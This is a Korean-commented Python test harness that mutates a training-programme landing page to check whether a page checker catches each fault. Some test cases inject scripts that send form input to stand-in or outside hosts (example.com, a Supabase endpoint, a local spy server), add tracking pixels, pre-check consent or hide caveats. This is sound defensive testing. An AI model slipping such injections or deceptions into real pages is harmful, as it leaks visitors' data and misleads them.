# -*- coding: utf-8 -*-
"""검사기를 검사한다 (2026-12-23 감사) — 멀쩡한 쪽을 한 군데씩 깨뜨린 사본을 만들어, 검사기가 「잡아야 할 이름으로」 잡는지 본다.
멀쩡하게 바꾼 사본(헛경보 시험)은 통과해야 한다. 하나라도 어긋나면 종료 코드 1.

사용: python3 tools/sojt/깨뜨리기.py [--check check.py] [--root 저장소] [--only k1,f4] [--jobs 4] [--loose]
  --loose  쪽이 바뀌어 만들 수 없는 사본은 건너뛴다(본 가지의 옛 깨뜨리기로 새 검사기를 볼 때). 평소에는 만들지 못하면 실패다
검사기가 놓친 것을 사람이 찾으면 여기에 사본을 먼저 더하고, 잡도록 검사기를 고친다. 사본은 지우지 않는다.
"""
import argparse, concurrent.futures as cf, functools, http.server, importlib.util, json, os, re, subprocess, sys, tempfile, threading
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(os.path.dirname(HERE))

def R(a, b, n=1): return lambda s: s.replace(a, b, n) if a in s else None
def X(a, b): return lambda s: (lambda t, k: t if k else None)(*re.subn(a, b, s, count=1, flags=re.S))
def css(c): return R("</style>", c + "\n</style>")
def js(c): return R("</body>", "<script>" + c + "</script>\n</body>")
def both(*f):
    def g(s):
        for x in f:
            s = x(s) if s is not None else None
        return s
    return g
NEW, GONE, SIDE, MUST, PROMISE = "새 숫자 없음", "없어진 숫자 없음", "숫자 옆 글 그대로", "꼭 있는 문장", "약속 표현 없음"
LOAD, OUT, DIM, SEEN, HEAD = "불러오는 파일·스크립트 그대로", "바깥으로 나가는 요청 없음", "글자와 바탕의 대비", "꼭 있는 문장이 보임", "검색에 보이는 글·대표 주소 그대로"
FAKE, COVER, FORM, NAV, LIVE = "꾸밈으로 넣은 글·그림 없음", "누를 것이 가려지지 않음", "접수 폼 동작(전송은 막음)", "닻을 누르면 그 단원으로", "그려진 글 = 파일 글"
OK = ()      # 통과해야 하는 사본
# (이름, 무엇을 깨뜨리나, 만드는 법, 잡아야 하는 검사 가운데 하나) — 이름은 2026-12-23 감사 보고서의 기호를 이어 쓴다
CASES = [
 ("n1", "기한 이름표 맞바꿈", both(R("<b>선정</b><span>신청일부터", "<b>#</b><span>신청일부터"), R("<b>과정 개발</b>", "<b>선정</b>"), R("<b>#</b>", "<b>과정 개발</b>")), [SIDE]),
 ("n2", "사례의 전·뒤 낱말 맞바꿈", both(R(">전 15%", ">뒤 15%"), R(">뒤 8.5%", ">전 8.5%")), [SIDE, "막대 길이 = 숫자"]),
 ("n3", "목표를 실제로 바꿈", R("목표 ±0.2%", "뒤 ±0.2%"), [SIDE, "막대 길이 = 숫자"]),
 ("n3b", "목표 막대의 모양만 실제로 바꿈", R('class="n t" style="--w:40%"', 'class="n" style="--w:40%"'), ["막대 길이 = 숫자"]),
 ("n5", "공단 심사 문구 삭제", X(r'<p class="note">최종 참여 여부.*?</p>', ""), [MUST]),
 ("n6", "예시·한도 문구 삭제", X(r'<p class="lim">.*?</p>', ""), [MUST]),
 ("n7", "선정 보장·전액 환불 문구", R("접수 순서대로 받습니다.</p></div></details>", "선정을 보장합니다. 탈락하면 전액 돌려드립니다.</p></div></details>"), [PROMISE]),
 ("n7b", "띄어 쓴 약속", R("강의와 서류 준비는", "무 조건 됩니다. 100 % 됩니다. 강의와 서류 준비는"), [PROMISE, NEW]),
 ("n8", "2,300곳 → 2,300곳 이상 확정", both(R("2,300<small>곳", "2,300<small>곳 이상 확정")), [SIDE, PROMISE]),
 ("n8b", "결과 보고 기한을 옛 30일로", R("<em>14<small>일 안", "<em>30<small>일 안"), [NEW, GONE]),
 ("n8c", "표의 결과 보고 기한만 옛 30일로", R("끝난 뒤 14일 안", "끝난 뒤 30일 안"), [NEW, GONE]),
 ("n8d", "근무일 10일에서 「근무일」을 뺌", R('data-h="기한">근무일 10일 안', 'data-h="기한">10일 안'), [SIDE]),
 ("q1", "모든 기업이 된다고 바꿈", R("중소기업이면 해당합니다", "모든 기업이 해당합니다"), [MUST]),
 ("q2", "제외 업종도 된다고 바꿈", R("유해 업종은 참여가 제한됩니다", "유해 업종도 참여할 수 있습니다"), [MUST]),
 ("q3", "체불이 있어도 된다고 바꿈", R("체불이 있거나 산재 다발 사업장이면 참여가 제한됩니다", "체불이 있어도 참여할 수 있습니다"), [MUST]),
 ("q4", "추천 조건을 지움", R(". 여기서 S-OJT가 추천되어야 신청할 수 있습니다", ""), [MUST]),
 ("q5", "직원·숙련자 조건을 지움", R("<br>훈련받을 직원과, 그 일을 가르칠 사내 숙련자가 있어야 합니다.", ""), [MUST]),
 ("q6", "먼저 낸 신청 주의를 지움", R(", 그보다 먼저 낸 신청은 인정되지 않습니다.", "."), [MUST]),
 ("q7", "결과보고서를 강사가 쓴다고 바꿈", R("결과보고서는 사내강사가 쓰고, 강사 박찬영이 작성을 돕습니다.</p>", "결과보고서도 강사 박찬영이 만듭니다.</p>"), [MUST, "묻고 답하기 = 구조화 자료"]),
 ("n9", "전화 연결만 딴 번호", R('href="tel:010-9806-0422"', 'href="tel:010-1234-5678"'), ["전화 연결 = 화면 번호"]),
 ("n10", "새 숫자", R("처음 값은 품질관리", "평균 1,200만 원입니다. 처음 값은 품질관리"), [NEW]),
 ("n11", "숫자 자리 바꿈", both(R("전 8회", "전 #회"), R("뒤 12회", "뒤 8회"), R("#회", "12회")), ["숫자 자리 그대로"]),
 ("n12", "숫자 하나 지움", R("훈련생 2명 · ", ""), [GONE]),
 ("n13", "발표 비율을 막대와 함께 부풀림", both(R("<small>22.4%", "<small>32.4%"), R("width:22.4%", "width:32.4%")), [NEW]),
 ("k1", "네 곳 → 여섯 곳", R("2025년 훈련 네 곳", "2025년 훈련 여섯 곳"), [NEW]),
 ("k2", "절반으로 → 십분의 일로", R("시간 절반으로", "시간 십분의 일로"), [NEW, GONE]),
 ("k3", "3배 → 다섯 배", R("<em>3배</em>", "<em>다섯 배</em>"), [NEW, GONE]),
 ("k4", "숫자를 말로 숨김", R("<em>3배</em>", "<em>몇 갑절</em>"), [GONE]),
 ("m1", "첫 화면만 5배", R("<em>3배</em>", "<em>5배</em>"), [NEW]),
 ("m2", "동의 글을 광고 동의로", R("집지니(대표 박찬영)가 받는 데 동의합니다", "제휴사에 주고 광고 문자를 받는 데 동의합니다"), [MUST]),
 ("f1", "딴 스크립트가 적은 내용을 밖으로 보냄(받아 오기 방식)", "SPY", [OUT]),
 ("f1b", "접수 함수의 다른 주소로 실어 보냄", js("document.getElementById('go').addEventListener('click',function(){fetch('https://pnqyysuyrovgnmrchrrg.supabase.co/functions/v1/sojt-intake?c='+document.querySelector('[name=company]').value)})"), [OUT]),
 ("f1c", "신호 보내기 방식", js("document.getElementById('go').addEventListener('click',function(){navigator['send'+'Beacon']('https://example.com/x','a')})"), [OUT]),
 ("f1d", "소켓으로 보냄", js("new window['Web'+'Socket']('wss://example.com/x')"), [OUT]),
 ("f1e", "글꼴 주소에 실어 보냄", js("document.getElementById('go').addEventListener('click',function(){fetch('https://fonts.gstatic.com/x?c='+encodeURIComponent(document.querySelector('[name=company]').value),{mode:'no-cors'})})"), [OUT]),
 ("f2", "폼 칸 이름 바꿈", R('name="contact"', 'name="person"'), ["접수 폼 칸 그대로"]),
 ("f2b", "이름표만 맞바꿈", both(R("<label>업종<", "<label>#<"), R("<label>메일<", "<label>업종<"), R("<label>#<", "<label>메일<")), ["접수 폼 칸 그대로"]),
 ("f2c", "동의를 미리 눌러 둠", R('type="checkbox" id="ok"', 'type="checkbox" checked id="ok"'), ["접수 폼 칸 그대로"]),
 ("f3", "동의 글에서 받는 항목 뺌", R("연락처·업종·근로자 수", "연락처"), ["접수 폼 칸 그대로", MUST]),
 ("f4", "좁은 폭에서만 접수 단추 숨김", css("@media(max-width:600px){#go{display:none}}"), [FORM]),
 ("f5", "좁은 폭에서만 접수 칸 위에 투명 막", css("@media(max-width:600px){.fbox{position:relative}.fbox::after{content:'';position:absolute;inset:0;z-index:9}}"), [FORM, COVER]),
 ("f5b", "접수 단추를 투명하게", css("@media(max-width:600px){#go{opacity:0}}"), [COVER, DIM]),
 ("f6", "바깥 스크립트 한 줄", R("</body>", '<script src="https://example.com/a.js"></script></body>'), [LOAD]),
 ("f6b", "바깥 양식 파일", R("</head>", '<link rel="stylesheet" href="https://example.com/a.css"></head>'), [LOAD]),
 ("f6c", "바깥 그림으로 방문 추적", R("</footer>", '<img src="https://example.com/p.gif" alt=""></footer>'), [LOAD]),
 ("f6d", "표에 없는 그림", R("</footer>", '<img src="files/share2.png" alt="그림"></footer>'), [LOAD]),
 ("f6e", "사진 설명 글을 비움", R('alt="집지니가 그린 아파트 평면도. 방마다 이름과 면적이 적혀 있다"', 'alt=""'), [LOAD]),
 ("f6g", "그림 주소를 두 번 적어 바깥 그림", R('<img src="files/sys-jipjini.jpg"', '<img src="https://example.com/p.gif" src="files/sys-jipjini.jpg"'), [LOAD]),
 ("f6h", "image 꼬리표로 바깥 그림", R("</footer>", '<image src="https://example.com/p.gif"></footer>'), [LOAD]),
 ("f7", "전송 구간 고침", R("method: 'POST'", "method: 'PUT'"), ["접수 전송 구간 그대로"]),
 ("f8", "스크립트로 글을 바꿔치기", js("setTimeout(function(){document.querySelector('.who').textContent='고용노동부가 직접 합니다.'},50)"), [LIVE]),
 ("a1", "좁은 폭에서 닻이 머리띠 뒤로", css("@media(max-width:600px){section{scroll-margin-top:-90px!important;padding-top:0!important}html{scroll-padding-top:0!important}}"), [NAV]),
 ("a2", "첫 화면 다섯 칸의 연결을 막음", css(".pipe.go5 a{pointer-events:none}"), [NAV, COVER]),
 ("a3", "제목을 단원 맨 아래로", X(r'(<section id="money">\s*)(<h2>.*?</h2>)(.*?)(</section>)', r"\1\3\2\4"), [NAV]),
 ("a4", "없는 단원으로 가는 연결", R('<a href="#when">기한</a>', '<a href="#whenn">기한</a>'), ["닻 이동 대상 있음"]),
 ("a5", "단원 하나 통째로 삭제", X(r'<section id="why">.*?</section>', ""), ["단원 9개와 제목"]),
 ("q1z", "모두 예여도 결과 글이 그대로", R("ok ? '접수하시면", "false ? '접수하시면"), ["1분 확인 동작"]),
 ("q2z", "아니오인데 참여할 수 있다고 함", R("전화로 함께 확인해 드립니다. 접수 때 '하고 싶은 말'에 적어 주세요.", "참여할 수 있습니다."), [MUST]),
 ("q2b", "두 결과 글을 서로 바꿔 냄", both(R("textContent = ok ?", "textContent = no ?"), R(": no ? \"전화로", ": ok ? \"전화로")), ["1분 확인 동작"]),
 ("q3z", "대표 주소를 남의 사이트로", R('rel="canonical" href="https://jipjini.com/sojt/"', 'rel="canonical" href="https://example.com/"'), [HEAD]),
 ("c1", "계산식 배수 바꿈", R("t = one * 3", "t = one * 2"), ["계산기 식 = 화면"]),
 ("c2", "계산 막대만 부풀림", R("t ? '33.33%'", "t ? '10%'"), ["계산기 식 = 화면"]),
 ("c3", "고정한 훈련 시간을 80으로", R('min="34" max="34" value="34"', 'min="34" max="34" value="80"'), ["계산기 식 = 화면"]),
 ("c3b", "훈련생 눈금 끝을 옛 20명으로", R('max="10"', 'max="20"'), ["계산기 식 = 화면"]),
 ("g1", "그림에 글을 넣음", R("</h1>", '</h1><svg width="300" height="40"><text y="20">최대 5,000만 원 무료</text></svg>'), [LOAD]),
 ("g1b", "바탕 그림에 글을 넣음", css(".fh{background:url(data:image/svg+xml,%3Csvg/%3E)}"), [LOAD, FAKE]),
 ("g2", "꾸밈 규칙으로 글을 넣음", css(".fh h1::after{content:' 최대 5,000만 원 무료 보장'}"), [FAKE]),
 ("g3", "단추 값에 글을 넣음", R("</form>", '<input type="button" value="Free 9,900원 Event"></form>'), [NEW, "영어 낱말 없음"]),
 ("s1", "묻고 답하기 글만 고침", R("출석 대장은 강사 박찬영이 만들고 회사가 확인해 서명합니다. 결과보고서는 사내강사가 쓰고, 강사 박찬영이 작성을 돕습니다.</p>", "출석 대장은 회사가 만들고 서명합니다. 결과보고서는 사내강사가 쓰고, 강사 박찬영이 작성을 돕습니다.</p>"), ["묻고 답하기 = 구조화 자료"]),
 ("s2", "구조화 자료에 별점·후기", R("</head>", '<script type="application/ld+json">{"@type":"Product","aggregateRating":{"ratingValue":4.9,"reviewCount":1280}}</script></head>'), ["묻고 답하기 = 구조화 자료", NEW]),
 ("s3", "검색 설명에 공식 지정·전액 국비", R('name="description" content="', 'name="description" content="공식 지정 기관. 전액 국비 보장. '), [HEAD, PROMISE]),
 ("s4", "검색에 공개", R('content="noindex"', 'content="index,follow"'), ["검색 공개 여부 그대로"]),
 ("s5", "인테리어 사이트 지도가 다시 붙음", R("</body>", '<!--SITENAV--><div class="jj-map"><a href="../request.html">견적 신청</a></div><!--/SITENAV--></body>'), ["단원 밖의 글 없음"]),
 ("s6", "상담 도우미가 다시 붙음", R("</body>", '<script src="../assets/chatbot.js" defer></script></body>'), [LOAD]),
 ("v1", "출처·주의 글을 거의 흰색으로", css(".src,.note{color:#f4f4f4!important}"), [DIM]),
 ("v2", "주의 글 투명도 4%", css(".note,.lim{opacity:.04}"), [DIM, SEEN]),
 ("v3", "주의 글을 숨김", css(".note{display:none}"), [SEEN]),
 ("v3b", "동의 글의 뒷부분을 화면 밖으로", css(".agx{position:absolute;left:-9999px}"), [SEEN]),
 ("v3c", "주의 글을 오려 냄", css(".lim{clip-path:inset(50%)}"), [DIM, SEEN]),
 ("v4", "좁은 폭에서 글이 겹침", css("@media(max-width:600px){.f1 .cost .lim{margin-top:-44px}}"), ["글 겹침 없음"]),
 ("v6", "본문 전체를 60%로 축소", css("main{transform:scale(.6)}"), ["글자 크기"]),
 ("v6b", "배율로 축소", css("main{zoom:.6}"), ["글자 크기"]),
 ("v7", "단추 글자색 = 바탕색", css(".fbox button{color:#1F5E2E!important;background:#1F5E2E!important}"), [DIM]),
 ("v8", "글자를 11px 로", css(".note{font-size:11px!important}"), ["글자 크기"]),
 ("v9", "줄 간격을 붙임", css(".src{line-height:1.1!important}"), ["줄 간격"]),
 ("v10", "그림자", css(".fbox{box-shadow:0 4px 12px #0003}"), ["그림자·그라데이션 없음(이 쪽 CSS)"]),
 ("e1", "낡은 부호 그림글자", R("<h2>왜 서둘러", "<h2>⏰ ▶ ℹ 왜 서둘러"), ["이모지 없음"]),
 ("e2", "문자 참조로 쓴 로켓", R("<h2>왜 서둘러", "<h2>&#128640; 왜 서둘러"), ["이모지 없음"]),
 ("e3", "꾸밈 규칙의 불꽃", css("h2::before{content:'\\1F525'}"), [FAKE]),
 ("e4", "로켓 글자", R("<h2>왜 서둘러", "<h2>🚀 왜 서둘러"), ["이모지 없음"]),
 ("w1", "전각·한 글자 영어", R("<h2>왜 서둘러", "<h2>ＡＩ A 왜 서둘러"), ["영어 낱말 없음"]),
 ("w2", "금지 낱말", R("강의와 서류 준비는", "상주 직원이 있습니다. 강의와 서류 준비는"), ["금지 낱말 없음"]),
 ("w3", "비용 언급", R("강의와 서류 준비는", "컨설팅 비용은 따로 없습니다. 강의와 서류 준비는"), ["컨설팅 비용 언급 없음"]),
 ("w3b", "무료 문장을 부풀림", R("회사가 저희에게 내는 비용은 없습니다.", "컨설팅 비용도 훈련도 모두 무료입니다."), ["컨설팅 비용 언급 없음"]),
 ("j1", "안 되는 업종을 된다고", R("기계 · 재료 ·", "음식서비스 · 기계 · 재료 ·"), ["숫자 옆 글 그대로"]),
 ("j2", "지원 분야 수를 부풀림", R("모두 16개 분야가", "모두 24개 분야가"), [NEW, GONE]),
 ("j3", "강사 이력을 졸업으로", R("석사과정 수료", "석사 졸업"), [MUST]),
 ("j4", "내려받기 주소를 딴 곳으로", R("attachSeq=581305", "attachSeq=111111"), ["불러오는 파일·스크립트 그대로"]),
 ("j5", "자료 옆 14일 주의를 30일로", R("2027년 공고는 14일 안입니다. 14일에", "2027년 공고도 30일 안입니다. 30일에"), [NEW, GONE]),
 ("j6", "찬 자리 칸만 하나 더 칠함", R('<i class="on"></i><i></i>', '<i class="on"></i><i class="on"></i>'), ["센 숫자 = 실제 개수"]),
 ("j7", "찬 자리 11곳을 14곳으로", R("15곳 중 11곳이 찼습니다", "15곳 중 14곳이 찼습니다"), ["센 숫자 = 실제 개수", NEW]),
 ("j8", "내려받기 파일을 딴 파일로", R('href="files/qr-guide.pdf"', 'href="files/forms-2025.hwp"'), ["이어진 쪽·파일 있음"]),
 ("j9", "강사가 행정을 다 대신한다고", R("행정 일은 강사가 끝까지 돕습니다", "행정 일은 강사가 모두 대신합니다"), ["꼭 있는 문장", "꼭 있는 문장이 보임"]),
 ("j10", "시간표의 강사 시간만 바꿈", R("<b>30시간</b>", "<b>36시간</b>"), [NEW, GONE, "센 숫자 = 실제 개수"]),
 ("j11", "금요일 막대만 꽉 채움", R('<b>6시간</b><i style="--w:75%">', '<b>6시간</b><i style="--w:100%">'), ["센 숫자 = 실제 개수"]),
 ("j12", "시간표 머리칸을 맞바꿈", R('<th scope="col">강사 박찬영</th><th scope="col">사내강사</th>', '<th scope="col">사내강사</th><th scope="col">강사 박찬영</th>'), ["센 숫자 = 실제 개수"]),
 ("j13", "강사 수당 글을 되살림", R("결과 보고 뒤 신청</span>", "훈련비·강사 수당</span>"), ["금지 낱말 없음"]),
 ("j14", "훈련을 컨설팅이라 부름", R("<p>과정 개발과 외부 강의는 강사 박찬영이 합니다.</p>", "<p>체계적 현장훈련 컨설팅은 강사 박찬영이 합니다.</p>"), ["금지 낱말 없음"]),
 ("j15", "내는 비용이 하나도 없다고", R("강의와 서류 준비는", "회사가 내는 비용은 하나도 없습니다. 강의와 서류 준비는"), ["컨설팅 비용 언급 없음"]),
 ("j16", "사내강사 교육을 뺌", R("<li>사내강사 온라인 교육 7시간</li>", ""), [GONE]),
 ("w4", "새 업체 이름", R("강의와 서류 준비는", "대성정밀도 맡았습니다. 강의와 서류 준비는"), ["사례 업체 이름"]),
 ("w5", "사례 업체 이름 맞바꿈", both(R("<h4>진웅스틸", "<h4>#"), R("<h4>일공일오컴퍼니", "<h4>진웅스틸"), R("<h4>#", "<h4>일공일오컴퍼니")), ["사례 업체 이름"]),
 ("o1", "가로 넘침", css(".ab{width:2400px;display:block;min-width:2400px!important}"), ["가로 넘침 없음"]),
 ("o2", "넘침을 숨김으로 가림", css(".ab{min-width:2400px!important;display:block}body,main{overflow-x:hidden}"), ["가로 넘침 없음", "글 잘림 없음"]),
 ("o3", "넓은 표를 옆으로 미는 상자에", both(R('<table class="ab">', '<div style="overflow-x:auto"><table class="ab" style="min-width:2400px;display:block">'), R("</table>", "</table></div>")), ["가로 넘침 없음"]),
 ("h3", "성과 막대의 비율 글 삭제(멈추지 않고 실패로)", R(" <small>22.4%</small>", ""), ["막대 길이 = 숫자"]),
 ("h4", "사례 막대의 길이 값 삭제(멈추지 않고 실패로)", R(' style="--w:56.7%"', ""), ["막대 길이 = 숫자"]),
 ("h5", "구조화 자료가 깨짐(멈춰도 통과가 아니어야)", R('{"@context"', '{"@context'), ["*"]),
 ("t1", "표에서 할 일 한 줄 뺌", R("<li>과정평가</li>", ""), ["센 숫자 = 실제 개수"]),
 ("l1", "없는 파일로 이어짐", R('href="../privacy.html"', 'href="../privacyy.html"'), ["이어진 쪽·파일 있음"]),
 ("j1z", "스크립트 오류", js("없는것.부름()"), ["콘솔 오류 없음"]),
 ("z0", "빈 쪽", lambda s: "<!doctype html><html lang=ko><title>빈</title><body></body></html>", ["ALL"]),
 # 멀쩡한 변경 — 헛경보를 내면 실패
 ("ok0", "아무것도 안 바꿈", lambda s: s, OK),
 ("h1", "보통 낱말(뿌리산업·하이테크)", R("강의와 서류 준비는 강사 박찬영이 맡습니다.", "뿌리산업 현장도 하이테크 제조 현장도 같습니다. 강의와 서류 준비는 강사 박찬영이 맡습니다."), OK),
 ("h2", "해가 바뀐 바닥글", R("© 2026", "© 2027"), OK),
 ("h6", "숫자 없는 문장 다듬기", R("회사는 사람과 시간을 정하고 서류를 확인합니다.", "회사는 사람과 시간을 정하고, 서류를 확인합니다."), OK),
 ("h7", "여백 조금 넓힘", css(".gl{margin-top:36px}"), OK),
]
CODES = [x[0] for x in CASES]
assert len(CODES) == len(set(CODES)), "시험 번호가 겹침"     # 겹치면 뒤의 것이 돌지 않는다
SPECIAL = [("p1", "화면 도구가 없으면 통과가 아니어야"), ("p2", "실제 주소가 안 열리면 통과가 아니어야"), ("p3", "실제 주소가 저장소와 다르면 실패"), ("p4", "숫자 출처 칸이 비면 실패"),
           ("r1", "쪽과 기준을 같이 5배로 고치면 심사가 막음"), ("r2", "기준에서 주의 문구를 빼면 심사가 막음"), ("r3", "글자 크기 기준을 낮추면 심사가 막음"), ("r4", "일지에 대표 승인을 적으면 심사가 받음")]


def load(path, name="chk"):
    sp = importlib.util.spec_from_file_location(name, path); m = importlib.util.module_from_spec(sp); sys.dont_write_bytecode = True; sp.loader.exec_module(m); return m


def one(check, root, code):
    c = load(check); rules = json.load(open(os.path.join(os.path.dirname(check), "기준.json"), encoding="utf-8"))
    _, _, make, want = next(x for x in CASES if x[0] == code)
    src = open(os.path.join(root, "sojt/index.html"), encoding="utf-8").read(); hits, sv = [], None
    if make == "SPY":           # 이 컴퓨터 안의 시험 서버. 하나라도 닿으면 검사기가 내용을 흘린 것이다
        class Q(http.server.BaseHTTPRequestHandler):
            def do_GET(s): hits.append(s.path); s.send_response(200); s.end_headers()
            def log_message(s, *a): pass
        sv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Q); threading.Thread(target=sv.serve_forever, daemon=True).start()
        make = js(f"document.getElementById('go').addEventListener('click',function(){{fetch('http://127.0.0.1:{sv.server_port}/x?c='+document.querySelector('[name=company]').value)}})")
        rules["바깥_파일"]["안쪽_스크립트_수"] += 1      # 정적 검사가 먼저 잡지 않게 하고, 요청을 막는 문만 시험한다
    out = make(src)
    if out is None or (out == src and code != "ok0"): return code, None, "사본을 만들 수 없음(쪽의 글이 바뀜)"
    if code == "h2": rules["_시험_해"] = 1
    with tempfile.TemporaryDirectory() as d:
        f = os.path.join(d, "x.html"); open(f, "w", encoding="utf-8").write(out)
        def failed(static): r = c.inspect(f, rules, root, only_static=static); return r, [x["이름"] for x in r["항목"] if not x["통과"]]
        r, bad = failed(True)
        if want != OK and "ALL" not in want and set(want) & set(bad): return code, True, "파일 검사: " + ", ".join(set(want) & set(bad))
        r, bad = failed(False)
    if sv: sv.shutdown()
    if want == OK: return code, r["판정"] == "통과", r["판정"] + " " + ", ".join(bad) + " ".join(x["근거"][:120] for x in r["항목"] if not x["통과"])
    if want == ["*"]: return code, r["판정"] != "통과", "판정 " + r["판정"]
    if want == ["ALL"]: return code, len(bad) >= .8 * len(r["항목"]), f"{len(r['항목'])}가지 가운데 {len(bad)}가지 실패"
    return code, bool(set(want) & set(bad)) and not hits, ("화면 검사: " + ", ".join(set(want) & set(bad)) if set(want) & set(bad) else "놓침. 실패한 것: " + (", ".join(bad) or "없음")) + (f" · 시험 서버에 {len(hits)}번 닿음" if hits else "")


def special(check, root, code):
    c = load(check); R0 = json.load(open(os.path.join(os.path.dirname(check), "기준.json"), encoding="utf-8")); R1 = json.loads(json.dumps(R0))
    if code == "p1":
        with tempfile.TemporaryDirectory() as d:
            os.makedirs(d + "/playwright"); open(d + "/playwright/__init__.py", "w").write("raise ImportError('시험')")
            p = subprocess.run([sys.executable, check, "--root", root, "--out", d + "/o.json"], env={**os.environ, "PYTHONPATH": d}, capture_output=True, text=True)
            return code, p.returncode == 2 and json.load(open(d + "/o.json"))["판정"] == "없음", f"종료 코드 {p.returncode}"
    if code == "p2":
        r = c.inspect("http://127.0.0.1:9/sojt/", R0, root); return code, r["판정"] == "없음", "판정 " + r["판정"]
    if code == "p3":
        with tempfile.TemporaryDirectory() as d:
            f = d + "/x.html"; open(f, "w", encoding="utf-8").write(open(os.path.join(root, "sojt/index.html"), encoding="utf-8").read().replace("</h1>", " 다른 글</h1>"))
            sv, u = c.serve(f, root); R1["접수_폼"]["전송_주소"] = u; r = c.inspect(u, R1, root, only_static=True); sv.shutdown()
        bad = [x["이름"] for x in r["항목"] if not x["통과"]]; return code, "저장소와 같음" in bad, ", ".join(bad[:4])
    if code == "p4":
        R1["숫자"]["허용"]["money"][0]["출처"] = ""; r = c.inspect(os.path.join(root, "sojt/index.html"), R1, root, only_static=True)
        bad = [x["이름"] for x in r["항목"] if not x["통과"]]; return code, "숫자마다 출처 있음" in bad, ", ".join(bad)
    v = load(os.path.join(os.path.dirname(check), "변경심사.py"), "v"); log = "- 기준 변경: 2026-12-23 · 시험 · 앞 → 뒤 · 까닭\n"
    if code in ("r1", "r4"):
        for e in R1["숫자"]["허용"]["첫 화면"]:
            if e["값"] == "3배": e["값"] = "5배"
        got = v.compare(R0, R1, log + ("- 대표 승인: 2026-12-23 · 배수 5배 · 「그렇게 해」\n" if code == "r4" else "")); return code, bool(got) == (code == "r1"), "; ".join(got) or "받음"
    if code == "r2": R1["꼭_있는_문장"].pop(0)
    else: R1["화면"]["본문_최소"] -= 3
    got = v.compare(R0, R1, ""); return code, bool(got), "; ".join(got)


def main():
    ap = argparse.ArgumentParser(); ap.add_argument("--check", default=os.path.join(HERE, "check.py")); ap.add_argument("--root", default=ROOT); ap.add_argument("--only", default="")
    ap.add_argument("--jobs", type=int, default=min(4, os.cpu_count() or 2)); ap.add_argument("--loose", action="store_true"); a = ap.parse_args()
    a.check, a.root = os.path.abspath(a.check), os.path.abspath(a.root)
    only = [x for x in a.only.split(",") if x]; what = {x[0]: x[1] for x in CASES + SPECIAL}; res = {}
    with cf.ProcessPoolExecutor(a.jobs) as ex:
        jobs = {ex.submit(one, a.check, a.root, x[0]): x[0] for x in CASES if not only or x[0] in only}
        jobs.update({ex.submit(special, a.check, a.root, x[0]): x[0] for x in SPECIAL if not only or x[0] in only})
        for j in cf.as_completed(jobs):
            try: k, good, why = j.result()
            except Exception as e: k, good, why = jobs[j], False, f"시험이 멈춤: {type(e).__name__} {str(e)[:200]}"
            res[k] = (good, why)
    skip = [k for k, v in res.items() if v[0] is None]; miss = [k for k, v in res.items() if v[0] is False] + ([] if a.loose else skip)
    for k in what:
        if k in res: print(f"{'맞음' if res[k][0] else '건너뜀' if res[k][0] is None else '틀림'}  {k:4} {what[k]} — {res[k][1]}")
    if not res: miss.append("시험한 사본이 없음")
    if a.loose and len(skip) > len(res) / 3: miss.append("건너뛴 사본이 너무 많음")
    ok = {x[0] for x in CASES if x[3] == OK}
    print(f"사본 {len(res)}가지 · 맞음 {sum(v[0] is True for v in res.values())} · 틀림 {len(miss)} (깨뜨린 것 {len(set(res) - ok)}, 멀쩡한 것 {len(set(res) & ok)})")
    if miss: print("틀린 것: " + ", ".join(miss))
    return 1 if miss else 0


if __name__ == "__main__": sys.exit(main())
